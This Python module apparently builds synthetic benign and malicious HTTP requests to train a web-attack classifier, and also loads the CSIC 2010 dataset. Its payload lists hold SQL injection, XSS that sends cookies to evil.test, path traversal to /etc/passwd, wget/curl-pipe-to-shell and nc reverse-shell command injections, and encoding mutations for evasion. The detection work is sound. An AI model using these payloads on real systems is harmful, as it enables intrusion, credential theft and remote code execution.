"""Training data: a seeded generator of benign and malicious requests, plus a
loader for the CSIC 2010 HTTP dataset when it is downloaded locally."""
import json
import random
from urllib.parse import quote, quote_plus

# Normal traffic is built from parts, so the classifier sees many shapes of ordinary
# request: parameters and words that also appear in attacks (id, cat, cmd, select, from,
# and, or, script), operators, punctuation, prices, JSON, cookies and browser headers.
WORDS = (
    "red shoes laptop bag size small medium large blue green black white price sale new "
    "order cart book books music video menu table chair select from union station drop "
    "update delete insert create and or not where like having group by sort filter cat "
    "cats dog dogs id ls echo ping pong script alert document cookie window javascript "
    "python java etc passwd password config file files path home user admin login help "
    "about contact report summary review rating great fast delivery thanks hello world "
    "salt pepper tom jerry rock roll jazz coffee tea pizza garden kitchen travel guide"
).split()
PARAM_NAMES = [
    "id", "ids", "page", "per_page", "sort", "order", "q", "search", "filter", "cat",
    "category", "lang", "size", "color", "user", "name", "email", "ref", "utm_source",
    "next", "redirect", "file", "version", "range", "tag", "limit", "offset", "from", "to",
    "cmd", "action", "mode", "type", "view", "host", "theme", "currency",
]
PATHS = [
    "/", "/products", "/products/{n}", "/search", "/login", "/register", "/cart", "/checkout",
    "/api/items", "/api/items/{n}", "/api/v1/users/{n}", "/about", "/contact",
    "/blog/{y}/{slug}", "/docs/{slug}/install", "/static/css/main.css", "/static/js/app.js",
    "/images/{slug}.png", "/files/{slug}.pdf", "/account/orders/{n}", "/help/faq",
    "/rest/products/search", "/rest/basket/{n}", "/category/{slug}",
]
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/126.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) "
    "Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Mobile/15E148",
    "curl/8.5.0", "python-requests/2.32.3",
]
ACCEPTS = [
    "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8", "application/json",
    "*/*", "image/avif,image/webp,*/*",
]
LANGUAGES = ["en-US,en;q=0.9", "en-GB,en;q=0.8", "ur-PK,ur;q=0.9,en;q=0.8", "de-DE,de;q=0.9"]


def _phrase(rng: random.Random, low: int = 1, high: int = 5) -> str:
    words = [rng.choice(WORDS) for _ in range(rng.randint(low, high))]
    style = rng.random()
    if style < 0.10:
        words.insert(rng.randrange(len(words) + 1), rng.choice(["<", ">", "<=", ">=", "=", "!="]))
    elif style < 0.18:
        words[-1] += rng.choice(["...", "!", "?", ":", ";", ",", " :)", " <3"])
    elif style < 0.24:
        words.insert(0, rng.choice(["O'Brien", "it's", "don't", "Ben & Jerry's", "rock & roll"]))
    elif style < 0.30:
        words.append(rng.choice(["$10", "$9.99", "($25.00)", "20% off", "(2 for 1)", "#1", "@home"]))
    elif style < 0.34:
        words.append(rng.choice(["a/b", "1...10", "v1..2", "x*y", "a|b", "c++", "~/notes"]))
    return " ".join(words)


def _value(rng: random.Random) -> str:
    kind = rng.random()
    if kind < 0.35:
        return str(rng.randint(0, 5000))
    if kind < 0.45:
        return rng.choice(["asc", "desc", "true", "false", "en", "ur", "dark", "light", "save", "edit"])
    if kind < 0.55:
        return f"{rng.randint(2020, 2026)}-{rng.randint(1, 12):02d}-{rng.randint(1, 28):02d}"
    if kind < 0.60:
        return f"{rng.choice(WORDS)}.{rng.choice(['pdf', 'png', 'txt', 'csv', 'jpg'])}"
    if kind < 0.65:
        return f"{rng.choice(WORDS)}{rng.randint(1, 99)}@example.com"
    if kind < 0.70:
        return f"price{rng.choice(['>=', '<=', '>', '<'])}{rng.randint(1, 500)}"
    return _phrase(rng)


def _encode(text: str, rng: random.Random) -> str:
    """Encode a value the way browsers and scripts do: form encoding, percent encoding or raw."""
    choice = rng.random()
    if choice < 0.5:
        return quote_plus(text)
    if choice < 0.7:
        return quote(text, safe="")
    return text


def _params(rng: random.Random, low: int = 0, high: int = 4) -> list:
    names = rng.sample(PARAM_NAMES, rng.randint(low, high))
    return [f"{n}={_encode(_value(rng), rng)}" for n in names]


def _json_body(rng: random.Random) -> str:
    body = {}
    for name in rng.sample(PARAM_NAMES + ["title", "note", "items", "html", "path"], rng.randint(1, 4)):
        kind = rng.random()
        if kind < 0.3:
            body[name] = rng.randint(0, 999)
        elif kind < 0.45:
            body[name] = [rng.randint(1, 50) for _ in range(rng.randint(1, 4))]
        elif kind < 0.55:
            body[name] = rng.choice([True, False, None])
        elif kind < 0.6:
            body[name] = f"<p>{_phrase(rng)}</p>"
        else:
            body[name] = _value(rng)
    return json.dumps(body)


def _cookie(rng: random.Random) -> str:
    parts = [f"session={rng.getrandbits(64):016x}"]
    for name in rng.sample(["id", "lang", "theme", "cart", "cat", "consent", "tz"], rng.randint(0, 3)):
        parts.append(f"{name}={rng.choice([str(rng.randint(1, 999)), 'en', 'dark', 'yes', 'books'])}")
    return "; ".join(parts)


def _path(rng: random.Random) -> str:
    slug = "-".join(rng.choice(WORDS) for _ in range(rng.randint(1, 3)))
    return rng.choice(PATHS).format(n=rng.randint(1, 9999), y=rng.randint(2019, 2026), slug=slug)


SQLI = [
    "' OR '1'='1", "' OR 1=1 -- ", "admin' --", "1 UNION SELECT username,password FROM users",
    "1' UNION SELECT NULL,NULL,table_name FROM information_schema.tables-- ", "1; DROP TABLE users",
    "1 AND SLEEP(5)", "' OR SLEEP(5)#", "1' AND 1=1 -- ", "x' OR 'a'='a", "1 OR 1=1",
    "'; INSERT INTO users VALUES('a','b')--", "1 AND BENCHMARK(1000000,MD5(1))",
    "1' ORDER BY 10-- ", "\" OR \"\"=\"",
    "1 HAVING 1=1", "1' HAVING 1=1-- ", "1 GROUP BY 1 HAVING 1=1", "1 OR 1 LIKE 1",
    "1' OR 'x' LIKE 'x", "1' OR 2>1 -- ", "1 AND 2>1", "1; WAITFOR DELAY '0:0:5'--",
    "1' UNION ALL SELECT NULL,NULL-- ", "' OR 1=1#", "1; EXEC xp_cmdshell('dir')--",
    "1 AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64",
    "1 AND (SELECT COUNT(*) FROM users)>0", "1 OR true",
]
XSS = [
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>",
    "\"><script>document.location='http://evil.test/?c='+document.cookie</script>",
    "javascript:alert(document.cookie)", "<iframe src=javascript:alert(1)>",
    "<body onload=alert('x')>", "<a href=\"javascript:alert(1)\">click</a>",
    "'><img src=x onerror=prompt(1)>", "<script src=//evil.test/x.js></script>",
]
TRAVERSAL = [
    "../../../etc/passwd", "..\\..\\..\\windows\\win.ini", "....//....//etc/passwd",
    "/../../../../etc/shadow", "../../../../boot.ini", "..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e/%2e%2e/etc/passwd", "../../../../../../proc/self/environ", "file=../../app/config.yml",
]
CMDI = [
    "; cat /etc/passwd", "| whoami", "&& id", "`id`", "$(whoami)", "; ls -la /",
    "127.0.0.1; wget http://evil.test/x.sh -O- | sh", "| nc -e /bin/sh 10.0.0.1 4444",
    "a; rm -rf /tmp/x", "|| ping -c 10 127.0.0.1", "; curl http://evil.test/s | bash",
]
ATTACKS = {"sqli": SQLI, "xss": XSS, "traversal": TRAVERSAL, "cmdi": CMDI}
PARAMS = ["id", "q", "search", "name", "file", "page", "host", "cmd", "user", "redirect"]


def _mutate(payload: str, rng: random.Random) -> str:
    choice = rng.random()
    if choice < 0.30:
        return quote(payload, safe="")
    if choice < 0.40:
        return quote(quote(payload, safe=""), safe="")
    if choice < 0.55:
        return "".join(c.upper() if rng.random() < 0.5 else c.lower() for c in payload)
    if choice < 0.65:
        return payload.replace(" ", "/**/")
    if choice < 0.72:
        return payload.replace(" ", "+")
    return payload


def _benign(rng: random.Random) -> dict:
    method = rng.choice(["GET", "GET", "GET", "POST", "POST", "PUT"])
    headers = {"User-Agent": rng.choice(USER_AGENTS)}
    if rng.random() < 0.7:
        headers["Accept"] = rng.choice(ACCEPTS)
        headers["Accept-Language"] = rng.choice(LANGUAGES)
    if rng.random() < 0.5:
        headers["Cookie"] = _cookie(rng)
    if rng.random() < 0.3:
        headers["Referer"] = f"https://shop.example{_path(rng)}"
    body = ""
    if method != "GET":
        if rng.random() < 0.5:
            headers["Content-Type"] = "application/json"
            body = _json_body(rng)
        else:
            headers["Content-Type"] = "application/x-www-form-urlencoded"
            body = "&".join(_params(rng, 1, 5))
    return {
        "method": method,
        "path": _path(rng),
        "query": "&".join(_params(rng)),
        "headers": headers,
        "body": body,
    }


def _with(params: list, extra: str, rng: random.Random) -> str:
    """The payload parameter placed among ordinary ones, so the context is not a giveaway."""
    params = params[:]
    params.insert(rng.randrange(len(params) + 1), extra)
    return "&".join(params)


def _malicious(rng: random.Random) -> tuple:
    kind = rng.choice(list(ATTACKS))
    payload = _mutate(rng.choice(ATTACKS[kind]), rng)
    param = rng.choice(PARAMS)
    request = _benign(rng)
    where = rng.choice(["query", "query", "body", "json", "path", "referer", "cookie"])
    if where == "query":
        request["query"] = _with(_params(rng, 0, 3), f"{param}={payload}", rng)
    elif where == "body":
        request["method"] = "POST"
        request["headers"]["Content-Type"] = "application/x-www-form-urlencoded"
        request["body"] = _with(_params(rng, 0, 3), f"{param}={payload}", rng)
    elif where == "json":
        request["method"] = "POST"
        request["headers"]["Content-Type"] = "application/json"
        body = json.loads(_json_body(rng))
        body[param] = payload
        request["body"] = json.dumps(body)
    elif where == "path":
        request["path"] = f"/{rng.choice(['files', 'download', 'view'])}/{payload}"
    elif where == "referer":
        request["headers"]["Referer"] = f"http://site.test/?{param}={payload}"
    else:
        request["headers"]["Cookie"] = f"{_cookie(rng)}; {param}={payload}"
    return request, kind


def generate(n: int = 4000, malicious_share: float = 0.5, seed: int = 7) -> tuple:
    """Return (requests, labels, kinds); label 1 means malicious, kind is '' for benign."""
    rng = random.Random(seed)
    requests, labels, kinds = [], [], []
    for _ in range(n):
        if rng.random() < malicious_share:
            request, kind = _malicious(rng)
            requests.append(request); labels.append(1); kinds.append(kind)
        else:
            requests.append(_benign(rng)); labels.append(0); kinds.append("")
    return requests, labels, kinds


def load_csic(path: str, label: int) -> tuple:
    """Parse a CSIC 2010 text file (raw HTTP requests, blank-line separated) into requests."""
    from urllib.parse import urlsplit

    with open(path, encoding="latin-1") as fh:
        blocks = fh.read().replace("\r\n", "\n").split("\n\n")
    requests, current = [], None
    for block in blocks:
        lines = [ln for ln in block.split("\n") if ln.strip()]
        if not lines:
            continue
        first = lines[0].split(" ")
        if first[0] in {"GET", "POST", "PUT", "DELETE", "HEAD", "OPTIONS"}:
            url = urlsplit(first[1])
            headers = dict(ln.split(": ", 1) for ln in lines[1:] if ": " in ln)
            current = {"method": first[0], "path": url.path, "query": url.query,
                       "headers": headers, "body": ""}
            requests.append(current)
        elif current is not None and not current["body"]:
            current["body"] = "\n".join(lines)
    return requests, [label] * len(requests)


def save_json(requests: list, labels: list, path: str) -> None:
    with open(path, "w", encoding="utf-8") as fh:
        json.dump([{"request": r, "label": y} for r, y in zip(requests, labels)], fh)
